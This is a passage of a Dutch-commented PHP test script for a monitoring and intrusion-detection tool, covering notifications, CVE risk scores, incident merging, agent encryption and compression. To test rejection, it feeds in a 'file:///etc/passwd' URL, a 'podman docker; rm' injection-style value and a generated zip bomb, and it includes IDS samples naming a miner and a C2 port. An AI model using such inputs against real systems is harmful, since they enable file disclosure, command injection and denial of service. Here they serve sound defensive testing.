// 1.140.0: ntfy via een nep-server (php -S met een router die het verzoek bewaart; "fout"-token = 401)
$nd = sys_get_temp_dir() . '/rzmon-ntfy-' . getmypid();
@mkdir($nd);
file_put_contents("$nd/r.php", '<?php file_put_contents(__DIR__ . "/req.json", json_encode(["auth" => $_SERVER["HTTP_AUTHORIZATION"] ?? "", "body" => file_get_contents("php://input")]));'
    . ' if (($_SERVER["HTTP_AUTHORIZATION"] ?? "") === "Bearer fout") { http_response_code(401); echo "{\"error\":\"unauthorized\"}"; exit; } echo "{\"id\":\"x\"}";');
$port = 18000 + getmypid() % 1000;
$srv = proc_open([PHP_BINARY, '-S', "127.0.0.1:$port", "$nd/r.php"], [1 => ['file', '/dev/null', 'w'], 2 => ['file', '/dev/null', 'w']], $pipes);
for ($i = 0; $i < 50 && !@fsockopen('127.0.0.1', $port); $i++) {
    usleep(100000);
}
$nOk = Ntfy::send('🔴 Critical: web', "regel 1\nregel 2", 1, ['url' => 'https://rz.example/ack?x=1', 'url_title' => '✔ Bevestigen'],
    ['server' => "http://127.0.0.1:$port/", 'topic' => 'rzmon-test_1', 'token' => 'tk_abc']);
$req = json_decode((string) @file_get_contents("$nd/req.json"), true) ?: [];
$body = json_decode((string) ($req['body'] ?? ''), true) ?: [];
$nBad = Ntfy::send('t', 'm', 0, [], ['server' => "http://127.0.0.1:$port", 'topic' => 'rzmon-test', 'token' => 'fout']);
$nTopic = Ntfy::send('t', 'm', 0, [], ['server' => "http://127.0.0.1:$port", 'topic' => 'geen spaties/', 'token' => '']);
$nFile = Ntfy::send('t', 'm', 0, [], ['server' => 'file:///etc/passwd', 'topic' => 'x', 'token' => '']);
save_setting('pushover_enabled', '0');
save_setting('ntfy_enabled', '1');
save_setting('ntfy_server', "http://127.0.0.1:$port");
save_setting('ntfy_topic', 'rzmon-test');
save_setting('ntfy_token', 'gebruiker:wachtwoord');
$push = Push::send('Test', 'bericht', 2);
$req2 = json_decode((string) @file_get_contents("$nd/req.json"), true) ?: [];
save_setting('ntfy_enabled', '0');
proc_terminate($srv);
proc_close($srv);
array_map('unlink', glob("$nd/*") ?: []);
rmdir($nd);
ok($nOk['ok'] && ($body['topic'] ?? '') === 'rzmon-test_1' && ($body['title'] ?? '') === '🔴 Critical: web' && ($body['priority'] ?? 0) === 4
    && ($body['click'] ?? '') === 'https://rz.example/ack?x=1' && ($body['actions'][0]['label'] ?? '') === '✔ Bevestigen' && ($req['auth'] ?? '') === 'Bearer tk_abc',
    'ntfy: JSON met titel (emoji), prioriteit hoog = 4, knop Bevestigen en token');
ok(!$nBad['ok'] && str_contains((string) $nBad['error'], 'unauthorized') && !$nTopic['ok'] && !$nFile['ok'], 'ntfy: fout token, ongeldig onderwerp en geen http(s) worden geweigerd');
ok($push['ok'] && Push::enabled() === false && ($req2['auth'] ?? '') === 'Basic ' . base64_encode('gebruiker:wachtwoord')
    && (json_decode((string) ($req2['body'] ?? ''), true)['priority'] ?? 0) === 5, 'Push: alleen ntfy aan werkt (emergency = 5, gebruiker:wachtwoord als Basic)');

// 1.141.0: risicoscore, accepteren tot een datum, controle na bijwerken, SBOM
ok(Vulns::risk(4, 10.0, true, 1.0, true) === 100 && Vulns::risk(2, 5.3, false, null, false) === 27 && Vulns::risk(3, null, false, 0.01, false) > Vulns::risk(3, null, false, null, false)
    && Vulns::risk(3, 7.5, false, null, true) - Vulns::risk(3, 7.5, false, null, false) === 10, 'risicoscore: ernst, KEV, EPSS en bereikbaar tellen mee (0–100)');
q("INSERT INTO vuln_inventory (host_id, mgr, os_id, os_version, os_name, ecosystem, hash, packages, exposed, updated_at) VALUES (?, 'dpkg', 'debian', '12', 'Debian 12', 'Debian:12', 'abc', ?, ?, ?)",
    [$ha, json_encode([['libssl3', '3.0.11-1', 'amd64', 'openssl', '3.0.11-1'], ['openssh-server', '1:9.2p1-2', 'amd64', 'openssh', '1:9.2p1-2']]), json_encode([['openssh', 22, 'tcp']]), now()]);
q("INSERT INTO vuln_cve (cve, severity, cvss, kev, epss) VALUES ('CVE-2099-0001', 4, 9.8, 1, 0.5), ('CVE-2099-0002', 2, 5.0, 0, NULL), ('CVE-2099-0003', 3, 7.5, 0, 0.02)");
q("INSERT INTO vuln_findings (host_id, package, version, source, vuln_id, cve, fixed_version, first_seen) VALUES
   (?, 'openssl', '3.0.11-1', 'libssl3', 'DSA-1', 'CVE-2099-0001', '3.0.13-1', NOW()), (?, 'openssh', '1:9.2p1-2', 'openssh-server', 'DSA-2', 'CVE-2099-0002', NULL, NOW()),
   (?, 'openssh', '1:9.2p1-2', 'openssh-server', 'DSA-3', 'CVE-2099-0003', NULL, NOW())", [$ha, $ha, $ha]);
q("INSERT INTO vuln_ignore (cve, host_id, reason, until, created_by, created_at) VALUES ('CVE-2099-0002', ?, 'test', CURDATE() - INTERVAL 1 DAY, 'ci', NOW()),
   ('CVE-2099-0003', ?, 'test', CURDATE() + INTERVAL 30 DAY, 'ci', NOW())", [$ha, $ha]);
$vo = Vulns::overview();
$byCve = array_column(array_filter($vo['findings'], fn($f) => $f['host_id'] === $ha), null, 'cve');
ok(!$byCve['CVE-2099-0002']['ignored'] && $byCve['CVE-2099-0003']['ignored'] && $byCve['CVE-2099-0001']['risk'] === 85 && $byCve['CVE-2099-0003']['risk'] > Vulns::risk(3, 7.5, false, 0.02, false),
    'verlopen acceptatie telt weer mee, een lopende niet; openssh luistert op het netwerk (hoger risico)');
$sb = Vulns::sbom($ha);
$purls = array_column($sb['components'] ?? [], 'purl');
$v1 = array_values(array_filter($sb['vulnerabilities'] ?? [], fn($v) => $v['id'] === 'CVE-2099-0001'))[0] ?? [];
ok(($sb['bomFormat'] ?? '') === 'CycloneDX' && in_array('pkg:deb/debian/libssl3@3.0.11-1?arch=amd64&distro=debian-12&upstream=openssl', $purls, true)
    && ($v1['affects'][0]['ref'] ?? '') === 'pkg:deb/debian/libssl3@3.0.11-1?arch=amd64&distro=debian-12&upstream=openssl' && ($v1['ratings'][0]['severity'] ?? '') === 'critical'
    && in_array(['name' => 'cisa:kev', 'value' => 'true'], $v1['properties'] ?? [], true), 'SBOM: CycloneDX met purl per pakket en de kwetsbaarheden eraan gekoppeld');
// Bijwerken via de agent gelukt; daarna een nieuwe softwarelijst en een scan zonder de openssl-CVE
$upAt = date('Y-m-d H:i:s', time() - 120);
q('UPDATE hosts SET vuln_upgrade_status = ? WHERE id = ?', [json_encode(['state' => 'ok', 'at' => $upAt, 'pkgs' => ['libssl3', 'openssh-server']]), $ha]);
q("INSERT INTO vuln_resolved (host_id, package, version, cve, severity, first_seen, resolved_at) VALUES (?, 'openssl', '3.0.11-1', 'CVE-2099-0001', 4, NOW(), NOW())", [$ha]);
q("DELETE FROM vuln_findings WHERE host_id = ? AND cve = 'CVE-2099-0001'", [$ha]);
q("UPDATE vuln_findings SET fixed_version = '1:9.2p1-3' WHERE host_id = ? AND cve = 'CVE-2099-0003'", [$ha]);
$ver = Vulns::verifyUpgrade($ha);
ok(($ver['fixed'] ?? null) === 1 && ($ver['still'] ?? []) === ['openssh' => 1] && Vulns::verifyUpgrade($ha) === null
    && (Vulns::overview()['resolved'] ?? 0) >= 1, 'na bijwerken gecontroleerd: 1 opgelost, openssh nog open (met oplossing); maar één keer');
q('DELETE FROM vuln_findings WHERE host_id = ?', [$ha]);
q('DELETE FROM vuln_inventory WHERE host_id = ?', [$ha]);
q("DELETE FROM vuln_ignore WHERE cve LIKE 'CVE-2099-%'");
q('UPDATE hosts SET vuln_upgrade_status = NULL WHERE id = ?', [$ha]);

// 1.142.0: incidenten uit monitoring en IDS, status/eigenaar/notities, vanzelf opgelost; en het rapport
q("INSERT INTO checks (host_id, type, name, status, problem_since, last_message) VALUES (?, 'ping', 'inc-ping', 2, NOW() - INTERVAL 10 MINUTE, 'onbereikbaar')", [$ha]);
$icid = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, name, status, problem_since) VALUES (?, 'ping', 'inc-kort', 2, NOW() - INTERVAL 1 MINUTE)", [$ha]);
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, status) VALUES (?, 2, 'test', 'inc-1', 'Brute force', 'open')", [$ha]);
$idsId = (int) db()->lastInsertId();
$n1 = Incidents::sync();
$c1 = (int) q('SELECT COUNT(*) FROM incidents')->fetchColumn();
Incidents::sync();
$n2 = (int) q('SELECT COUNT(*) FROM incidents')->fetchColumn() - $c1;   // geen nieuwe incidenten (samenvoegen mag wel)
$ci = q("SELECT * FROM incidents WHERE source = 'check' AND ref_id = ?", [$icid])->fetch();
// 1.144.0: een IDS-melding kan ook een stap van een ander (samengevoegd) incident zijn
$ii = q("SELECT * FROM incidents WHERE source = 'ids' AND (ref_id = ? OR id = (SELECT incident_id FROM incident_refs WHERE ref_id = ? LIMIT 1))", [$idsId, $idsId])->fetch();
ok($n1 >= 2 && $n2 === 0 && $ci && $ii && !q("SELECT 1 FROM incidents i JOIN checks c ON c.id = i.ref_id WHERE c.name = 'inc-kort'")->fetchColumn(),
    'incidenten: critical check (≥ 5 min) en IDS-incident, één keer; korte storing niet');
$adm = (string) q('SELECT username FROM users ORDER BY id LIMIT 1')->fetchColumn();
$e1 = Incidents::update((int) $ci['id'], $adm, null, $adm, 'router herstart');
$after = q('SELECT status, owner FROM incidents WHERE id = ?', [$ci['id']])->fetch();
$e2 = Incidents::update((int) $ci['id'], $adm, 'bestaat-niet', null, null);
ok($e1 === null && $after['status'] === 'ack' && $after['owner'] === $adm && $e2 !== null
    && (int) q("SELECT COUNT(*) FROM incident_notes WHERE incident_id = ? AND kind = 'note'", [$ci['id']])->fetchColumn() === 1, 'eigenaar kiezen zet hem in behandeling; notitie bewaard; onbekende status geweigerd');
q('UPDATE checks SET status = 0, problem_since = NULL WHERE id = ?', [$icid]);
Incidents::update((int) $ii['id'], $adm, 'resolved', null, null);
Incidents::sync();
ok(q('SELECT status FROM incidents WHERE id = ?', [$ci['id']])->fetchColumn() === 'resolved' && q('SELECT status FROM ids_incidents WHERE id = ?', [$idsId])->fetchColumn() === 'done'
    && str_contains((string) q("SELECT text FROM incident_notes WHERE incident_id = ? AND kind = 'status' ORDER BY id DESC LIMIT 1", [$ci['id']])->fetchColumn(), 'OK'),
    'check weer OK: vanzelf opgelost (met notitie); IDS-incident zelf gesloten: ook in IDS afgehandeld');
$rep = Report::html('7d');
ok(str_contains($rep, '<h2>Incidenten</h2>') && str_contains($rep, 'inc-ping') && str_contains($rep, 'Beschikbaarheid') && !str_contains($rep, '<script'),
    'rapport: losse HTML met samenvatting en incidenten, zonder scripts');
q("DELETE FROM checks WHERE name IN ('inc-ping', 'inc-kort')");

// 1.143.0: een oud (bcrypt-)wachtwoord werkt nog, en wordt bij het inloggen ongemerkt Argon2id; daarna werkt het ook
require_once SM_ROOT . '/src/auth.php';
$_SERVER['REMOTE_ADDR'] = $_SERVER['REMOTE_ADDR'] ?? '127.0.0.1';
q("DELETE FROM users WHERE username = 'ci-rehash'");
q("INSERT INTO users (username, password_hash, role) VALUES ('ci-rehash', ?, 'user')", [password_hash('Oud-wachtwoord-1', PASSWORD_BCRYPT)]);
$l1 = @login('ci-rehash', 'Oud-wachtwoord-1');
$h1 = (string) q("SELECT password_hash FROM users WHERE username = 'ci-rehash'")->fetchColumn();
$l2 = @login('ci-rehash', 'Oud-wachtwoord-1');
$l3 = @login('ci-rehash', 'fout');
ok($l1 === 'ok' && $l2 === 'ok' && $l3 === false && (!defined('PASSWORD_ARGON2ID') || str_starts_with($h1, '$argon2id$')) && password_verify('Oud-wachtwoord-1', hash_password('Oud-wachtwoord-1')),
    'wachtwoord: oud bcrypt werkt, wordt bij inloggen Argon2id en werkt daarna nog; fout wachtwoord niet');
q("DELETE FROM users WHERE username = 'ci-rehash'");

// 1.144.0: urgentie, risico per server en samengevoegde IDS-incidenten
$u1 = Urgency::score(2, 120, true, 2, true);
$u2 = Urgency::score(2, 5, false, 0, false);
$u3 = Urgency::score(1, 0, false, 0, false);
ok($u1['score'] > $u2['score'] && $u2['score'] > $u3['score'] && $u1['score'] <= 100 && in_array('bereikbaar van buiten', $u1['why'], true),
    'urgentie: critical + lang + bereikbaar + afhankelijk + beveiliging boven een korte critical, boven een warning (' . $u1['score'] . '/' . $u2['score'] . '/' . $u3['score'] . ')');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-risk', '10.0.0.77', 'agent')");
$hr = (int) db()->lastInsertId();
q("INSERT INTO hosts (name, address, mode, parent_id) VALUES ('ci-risk-kind', '10.0.0.78', 'remote', ?)", [$hr]);
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip, status, created_at) VALUES (?, 1, 'bruteforce', 'bf1', 'Brute force SSH', '203.0.113.50', 'open', NOW() - INTERVAL 30 MINUTE)", [$hr]);
Incidents::sync();   // alleen een warning: nog geen incident
$noneYet = !q('SELECT 1 FROM incidents WHERE host_id = ?', [$hr])->fetchColumn();
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip, status, created_at) VALUES (?, 2, 'ssh_login', 'lg1', 'SSH-login van buiten', '203.0.113.50', 'open', NOW() - INTERVAL 20 MINUTE)", [$hr]);
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip, status, created_at) VALUES (?, 2, 'edr', 'p1', 'Verdacht proces /tmp/x', NULL, 'open', NOW() - INTERVAL 10 MINUTE)", [$hr]);
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip, status, created_at) VALUES (?, 2, 'chain', 'c1', 'Keten: Binnengekomen en uitgevoerd', '203.0.113.50', 'open', NOW() - INTERVAL 5 MINUTE)", [$hr]);
Incidents::sync();
Incidents::sync();   // de brute force (eerder, warning) komt er nu als stap bij
$incs = q("SELECT * FROM incidents WHERE host_id = ? AND source = 'ids'", [$hr])->fetchAll();
$grp = array_values(array_filter($incs, fn($i) => (int) q('SELECT COUNT(*) FROM incident_refs WHERE incident_id = ?', [$i['id']])->fetchColumn() >= 2))[0] ?? null;
ok($noneYet && $grp && str_starts_with((string) $grp['title'], '⛓ ci-risk:') && str_contains((string) $grp['title'], 'Brute force') && count($incs) === 1,
    'samenvoegen: brute force + login (zelfde IP) + verdacht proces + keten worden één incident (' . count($incs) . ')');
// Ander IP op een andere server: niet samengevoegd
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip, status, created_at) VALUES (?, 2, 'ssh_login', 'lg9', 'SSH-login van buiten', '198.51.100.9', 'open', NOW())", [$hb]);
Incidents::sync();
ok((bool) q("SELECT 1 FROM incidents WHERE host_id = ? AND ref_key = (SELECT CONCAT('ids:', id) FROM ids_incidents WHERE dkey = 'lg9')", [$hb])->fetchColumn(), 'ander IP op een andere server: eigen incident');
$info = Incidents::info((int) $grp['id']);
ok(count($info['steps']) >= 3 && $info['exposed'] && in_array('Internet (203.0.113.50)', $info['path'], true) && str_contains(implode(' ', $info['path']), 'ci-risk-kind'),
    'incident: stappen op volgorde, pad Internet → server → afhankelijke server');
$risk = HostRisk::all(true)[$hr] ?? null;   // vóór het sluiten: het incident is nog open
// Zelf sluiten: alle stappen ook in IDS afgehandeld
Incidents::update((int) $grp['id'], 'ci', 'resolved', null, null);
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND dkey IN ('bf1', 'lg1', 'c1') AND status = 'open'", [$hr])->fetchColumn() === 0, 'samengevoegd incident sluiten: alle stappen in IDS afgehandeld');
ok($risk !== null && $risk['score'] >= 15 && in_array($risk['level'], ['low', 'medium', 'high'], true)
    && (bool) array_filter($risk['factors'], fn($f) => str_contains($f[1], 'open incident')) && (bool) array_filter($risk['factors'], fn($f) => $f[1] === 'agent stil'),
    'risico per server: open incident en stille agent tellen mee (' . ($risk['score'] ?? '-') . ')');
$nowList = Home::now([['sev' => 0, 'icon' => '💡', 'text' => 'tip', 'go' => 'x'], ['sev' => 2, 'icon' => '💽', 'text' => 'disk vol', 'go' => 'dashboard']]);
$us = array_column($nowList, 'urgency');
ok($us === array_values(array_reverse(array_values(array_sort_copy($us)))) && end($nowList)['text'] === 'tip' && (bool) array_filter($nowList, fn($x) => $x['kind'] === 'inc'),
    'Nu doen: incidenten en aandachtspunten samen, op urgentie');
q('DELETE FROM hosts WHERE id IN (?, ?)', [$hr, $hr + 1]);

// 1.145.0: AgentCrypto (de versleutelde verbinding met de agents), zoals de agent zijn berichten maakt
$envelope = static function (string $key, string $plain, ?int $t = null, ?string $n = null): string {
    $sub = static fn(string $label) => hash_hmac('sha256', $label, (string) hex2bin($key));
    $t ??= time();
    $n ??= bin2hex(random_bytes(16));
    $iv = random_bytes(16);
    $d = base64_encode((string) openssl_encrypt($plain, 'aes-256-cbc', (string) hex2bin($sub('enc')), OPENSSL_RAW_DATA, $iv));
    $ivh = bin2hex($iv);
    $m = hash_hmac('sha256', "rzenc1|$t|$n|$ivh|$d", (string) hex2bin($sub('mac')));
    return json_encode(['rzenc' => 1, 't' => $t, 'n' => $n, 'iv' => $ivh, 'd' => $d, 'm' => $m]);
};
$fails0 = static function (callable $fn, string $want): bool {
    try {
        $fn();
        return false;
    } catch (RuntimeException $e) {
        return str_contains($e->getMessage(), $want);
    }
};
$kA = bin2hex(random_bytes(32));
$kB = bin2hex(random_bytes(32));
$env = $envelope($kA, '{"cpu":12}');
[$plain, $used, $nonce] = AgentCrypto::open($env, [$kA]);
ok($plain === '{"cpu":12}' && $used === $kA && AgentCrypto::isEnvelope($env), 'versleuteling: bericht van de agent klopt en wordt uitgepakt');
ok($fails0(fn() => AgentCrypto::open($env, [$kA]), 'al eens binnen'), 'versleuteling: hetzelfde bericht nog eens (replay) wordt geweigerd');
$bad = json_decode($envelope($kA, 'x'), true);
$bad['d'] = base64_encode('ander-inhoud-zelfde-lengte');
ok($fails0(fn() => AgentCrypto::open(json_encode($bad), [$kA]), 'handtekening'), 'versleuteling: gewijzigde inhoud valt op (handtekening)');
ok($fails0(fn() => AgentCrypto::open($envelope($kA, 'x'), [$kB]), 'handtekening'), 'versleuteling: verkeerde sleutel wordt geweigerd');
ok($fails0(fn() => AgentCrypto::open($envelope($kA, 'x', time() - 600), [$kA]), 'te oud') && $fails0(fn() => AgentCrypto::open($envelope($kA, 'x', time() + 600), [$kA]), 'toekomst'),
    'versleuteling: te oud of uit de toekomst (> 5 min) wordt geweigerd');
ok($fails0(fn() => AgentCrypto::open('{"rzenc":1,"t":1}', [$kA]), 'onvolledig'), 'versleuteling: onvolledig bericht wordt geweigerd');
// Nieuwe sleutel: de oude blijft nog even geldig (beide in de lijst), de nieuwe werkt meteen
[$p2, $u2] = AgentCrypto::open($envelope($kA, 'oud'), [$kB, $kA]);
ok($p2 === 'oud' && $u2 === $kA, 'versleuteling: na een nieuwe sleutel werkt de vorige nog (overgangstijd)');
// Antwoord van RzSense: de agent kan het controleren en uitpakken, en het hoort bij zijn verzoek (nonce)
$resp = json_decode(AgentCrypto::seal('{"ok":true}', $kA, $nonce), true);
$subA = static fn(string $label) => hash_hmac('sha256', $label, (string) hex2bin($kA));
$macOk = hash_equals(hash_hmac('sha256', "rzenc1r|{$resp['t']}|{$resp['rn']}|{$resp['iv']}|{$resp['d']}", (string) hex2bin($subA('mac'))), $resp['m']);
$dec = openssl_decrypt((string) base64_decode($resp['d']), 'aes-256-cbc', (string) hex2bin($subA('enc')), OPENSSL_RAW_DATA, (string) hex2bin($resp['iv']));
ok($macOk && $dec === '{"ok":true}' && $resp['rn'] === $nonce, 'versleuteling: antwoord van RzSense is gebonden aan het verzoek en voor de agent te controleren');
// Ondertekende GET (zonder inhoud): kenmerk:tijd:nonce:HMAC
$gn = bin2hex(random_bytes(16));
$gt = time();
$hdr = AgentCrypto::keyId($kA) . ":$gt:$gn:" . hash_hmac('sha256', "rzget1|agent_script|$gt|$gn", (string) hex2bin($subA('mac')));
[$gk] = AgentCrypto::verifyGet($hdr, [$kA], 'agent_script');
ok($gk === $kA && $fails0(fn() => AgentCrypto::verifyGet($hdr, [$kA], 'agent_script'), 'al eens binnen'), 'ondertekende GET: klopt, en tweemaal dezelfde wordt geweigerd');
$gn2 = bin2hex(random_bytes(16));
$hdr2 = AgentCrypto::keyId($kA) . ":$gt:$gn2:" . hash_hmac('sha256', "rzget1|agent_script|$gt|$gn2", (string) hex2bin($subA('mac')));
ok($fails0(fn() => AgentCrypto::verifyGet($hdr2, [$kA], 'agent_install'), 'handtekening'), 'ondertekende GET: geldt alleen voor de actie waarvoor hij gemaakt is');
// Koppelcode: hoofdletters en streepjes maken niet uit (zoals de agent hem berekent)
$pc = AgentCrypto::pairCreate($ha);
ok(AgentCrypto::pairKey(strtolower($pc['code'])) === AgentCrypto::pairKey(str_replace('-', '', $pc['code'])) && strlen($pc['code']) === 24
    && !preg_match('/[01OI]/', str_replace('-', '', $pc['code'])), 'koppelcode: 20 tekens zonder 0/O/1/I, hoofdletters en streepjes maken niet uit');

// 1.146.0: SLO's, "na de actie" en het aanvalspad
q("INSERT INTO hosts (name, address, mode, agent_seen) VALUES ('ci-q', '10.0.0.88', 'agent', NOW() - INTERVAL 20 MINUTE)");
$hq = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, name, status) VALUES (?, 'ping', 'q-ping', 0)", [$hq]);
$cq = (int) db()->lastInsertId();
// Twee storingen: melding na 2 minuten en na 12 minuten
q("INSERT INTO status_changes (check_id, from_status, to_status, created_at) VALUES (?, 0, 2, NOW() - INTERVAL 60 MINUTE), (?, 0, 2, NOW() - INTERVAL 30 MINUTE)", [$cq, $cq]);
q("INSERT INTO alerts (check_id, status, title, message, kind, created_at) VALUES (?, 2, 'x', 'x', 'notify', NOW() - INTERVAL 58 MINUTE), (?, 2, 'x', 'x', 'notify', NOW() - INTERVAL 18 MINUTE)", [$cq, $cq]);
$hostRow = q('SELECT * FROM hosts WHERE id = ?', [$hq])->fetch();
Quality::recordAgentGap($hostRow, time(), ['timing' => ['total' => 1500000, 'parts' => ['proxy' => 1300000, 'logs' => 20000]], 'ctr_busy' => 'podman']);   // 20 minuten stil: een gat
// 1.291.0: de reden van de stilte, uit het eerste rapport erna
$gr = (string) q('SELECT reason FROM agent_gaps WHERE host_id = ? ORDER BY id DESC LIMIT 1', [$hq])->fetchColumn();
ok(str_contains($gr, '25 min') && str_contains($gr, 'reverse proxy') && str_contains($gr, 'podman')
    && str_contains(Quality::gapReason(['backlog' => [1, 2, 3]]), '3') && Quality::gapReason([]) !== '' && Quality::gapReason(['timing' => ['total' => 30000]]) === Quality::gapReason([]),
    'stilte: reden met de lange ronde (en welk onderdeel), podman die niet antwoordde, nagestuurde metingen; anders een standaardtekst');
Quality::noteCtrBusy($hq, 'podman');
Quality::noteCtrBusy($hq, 'podman docker; rm');
Quality::noteCtrBusy($hq, null);
$cb = json_decode((string) q("SELECT value FROM agent_data WHERE host_id = ? AND metric = 'ctr_busy'", [$hq])->fetchColumn(), true);
ok(is_array($cb) && $cb['n'] === 2 && $cb['engines'] === 'podman docker rm' && $cb['to'] >= $cb['from'], 'podman/docker antwoordde niet: één periode, telt op, alleen letters');
$slo = Quality::slo(date('Y-m-d', time() - 86400), date('Y-m-d'));   // ook gisteren: rond middernacht vallen de storingen op de vorige dag
$mine = array_values(array_filter($slo['agents']['hosts'], fn($x) => $x['host'] === 'ci-q'))[0] ?? null;
ok($slo['notify']['n'] >= 2 && $slo['notify']['within'] >= 1 && $slo['notify']['within'] < $slo['notify']['n'] && $mine && $mine['secs'] >= 1100,
    'SLO: tijd tot melding (binnen/buiten 5 min) en een stille agent geteld');
// Na de actie: herstel 1 van 2 gelukt; blokkade vroegtijdig opgeheven; slimme drempels met meer warnings
Quality::recordHeal($hq, $cq, true, 'ok');
Quality::recordHeal($hq, $cq, false, 'mislukt');
q("INSERT INTO ids_blocks (host_id, ip, reason, auto, created_by, until, removed_at, removed_by) VALUES (?, '198.51.100.77', 'test', 1, 'automatisch', NOW() + INTERVAL 1 DAY, NOW(), 'admin')", [$hq]);
q("INSERT INTO change_log (at, kind, ref_id, action, label) VALUES (NOW() - INTERVAL 10 DAY, 'check', ?, 'smart', 'x')", [$cq]);
q("INSERT INTO status_changes (check_id, from_status, to_status, created_at) VALUES (?, 0, 1, NOW() - INTERVAL 5 DAY), (?, 0, 1, NOW() - INTERVAL 4 DAY), (?, 0, 1, NOW() - INTERVAL 3 DAY), (?, 0, 1, NOW() - INTERVAL 2 DAY)", [$cq, $cq, $cq, $cq]);
$lp = Quality::loops(30);
$hc0 = array_values(array_filter($lp['heal']['checks'], fn($x) => $x['id'] === $cq))[0] ?? null;
ok($hc0 && $hc0['n'] === 2 && $hc0['ok'] === 1 && $lp['blocks']['early'] >= 1 && (bool) array_filter($lp['smart'], fn($x) => $x['id'] === $cq),
    'na de actie: herstel 1/2 gelukt, blokkade vroegtijdig opgeheven, slimme drempels met meer ruis');
// Aanvalspad: poort 22 op alle adressen (openssh, kwetsbaar), 5432 alleen localhost, een afhankelijke server
q("INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, 'ports', ?, NOW())", [$hq, json_encode([['port' => 22, 'addr' => '0.0.0.0', 'proc' => 'sshd'], ['port' => 5432, 'addr' => '127.0.0.1', 'proc' => 'postgres']])]);
q("INSERT INTO vuln_inventory (host_id, mgr, os_id, os_version, os_name, ecosystem, hash, packages, exposed, updated_at) VALUES (?, 'dpkg', 'debian', '12', 'Debian', 'Debian:12', 'q', ?, ?, NOW())",
    [$hq, json_encode([['openssh-server', '1:9.2p1-2', 'amd64', 'openssh', '1:9.2p1-2']]), json_encode([['openssh-server', 22, 'tcp']])]);
q("INSERT IGNORE INTO vuln_cve (cve, severity, cvss, kev) VALUES ('CVE-2099-0222', 4, 9.0, 1)");
q("INSERT INTO vuln_findings (host_id, package, version, source, vuln_id, cve, fixed_version, first_seen) VALUES (?, 'openssh', '1:9.2p1-2', 'openssh-server', 'DSA-Q', 'CVE-2099-0222', '1:9.2p1-3', NOW())", [$hq]);
q("INSERT INTO hosts (name, address, mode, parent_id) VALUES ('ci-q-kind', '10.0.0.89', 'remote', ?)", [$hq]);
$wasVuln = setting('vuln_enabled', '0');
save_setting('vuln_enabled', '1');
$ex = HostRisk::exposure($hq);
save_setting('vuln_enabled', $wasVuln);
$p22 = array_values(array_filter($ex['ports'], fn($x) => $x['port'] === 22))[0] ?? null;
ok(count($ex['ports']) === 1 && $p22 && $p22['pkg'] === 'openssh-server' && ($p22['vuln']['cve'] ?? '') === 'CVE-2099-0222' && $p22['vuln']['kev'] && $ex['dependents'] === ['ci-q-kind'],
    'aanvalspad: alleen poorten buiten localhost, met pakket, ergste CVE en de afhankelijke server');
$rep = Report::html('7d');
ok(str_contains($rep, 'In één oogopslag') && str_contains($rep, 'Tijd tot melding (MTTD)') && str_contains($rep, 'grootste risico'), 'rapport: one-pager met MTTD/MTTR, SLO\'s en de grootste risico\'s');
q('DELETE FROM vuln_findings WHERE host_id = ?', [$hq]);
q('DELETE FROM vuln_inventory WHERE host_id = ?', [$hq]);
q("DELETE FROM hosts WHERE name IN ('ci-q', 'ci-q-kind')");

// 1.147.0: gecomprimeerde rapporten (agent 1.73.0): uitpakken, ook versleuteld, en een zip-bom of kapotte gzip weigeren
$json = json_encode(['agent_version' => '1.73.0', 'cpu' => ['pct' => 5], 'pad' => str_repeat('abc', 2000)]);
$gz = gzencode($json, 6);
// Zip-bom stapsgewijs maken (niet 64 MB tegelijk in het geheugen)
$bz = deflate_init(ZLIB_ENCODING_GZIP, ['level' => 9]);
$bomb = '';
$mb = str_repeat("\0", 1048576);
for ($i = 0; $i < 65; $i++) {
    $bomb .= deflate_add($bz, $mb, ZLIB_NO_FLUSH);
}
$bomb .= deflate_add($bz, '', ZLIB_FINISH);
unset($mb);
ok(AgentCrypto::unzip($json) === $json && AgentCrypto::unzip($gz) === $json && strlen($gz) < strlen($json) / 4
    && AgentCrypto::unzip("\x1f\x8b" . 'kapot') === null && AgentCrypto::unzip($bomb) === null,
    'compressie: gewoon blijft gewoon, gzip wordt uitgepakt, kapot of groter dan 64 MB geweigerd (zip-bom ' . round(strlen($bomb) / 1024) . ' kB)');
$kZ = bin2hex(random_bytes(32));
[$pz] = AgentCrypto::open($envelope($kZ, $gz), [$kZ]);
ok(AgentCrypto::unzip($pz) === $json, 'compressie: versleuteld bericht met gecomprimeerde inhoud (zoals agent 1.73.0 het stuurt) komt goed aan');

// 1.149.0: aanvalskaart: poort, dienst en richting afleiden, en de stromen per bron, doelwit en poort
$fo = fn(...$a) => Ids::flowOf(...$a);
$ssh = $fo('bruteforce', '1.2.3.4', 'Brute force op SSH vanaf 1.2.3.4', '', '1.2.3.4');
$dec = $fo('decoy_port', '1.2.3.4', 'Honeypot-poort 2323 benaderd vanaf 1.2.3.4', '', '1.2.3.4');
$sin = $fo('suricata', '1|5.6.7.8', 'Suricata: ET SCAN', '5.6.7.8:51000 → 192.168.1.10:3389 TCP · scan', '5.6.7.8');
$sout = $fo('suricata', '2|5.6.7.8', 'Suricata: ET C2', '192.168.1.10:40000 → 5.6.7.8:4444 TCP · c2', '5.6.7.8');
$ob = $fo('out_bad', 'xmrig|9.9.9.9', 'Uitgaande verbinding naar een bekende aanvaller: xmrig → 9.9.9.9', 'Poort 3333, lijst: x', '9.9.9.9');
$web = $fo('web_attack', 'ha|1.2.3.4', 'HA: 6 mislukte logins', '', '1.2.3.4');
ok($ssh === ['port' => 22, 'proto' => 'tcp', 'svc' => 'SSH', 'dir' => 'i'] && $dec['port'] === 2323 && $dec['svc'] === 'Honeypot'
    && $sin['dir'] === 'i' && $sin['port'] === 3389 && $sin['svc'] === 'RDP' && $sout['dir'] === 'o' && $sout['port'] === 4444
    && $ob['dir'] === 'o' && $ob['port'] === 3333 && $web['svc'] === 'Home Assistant' && $web['dir'] === 'i',
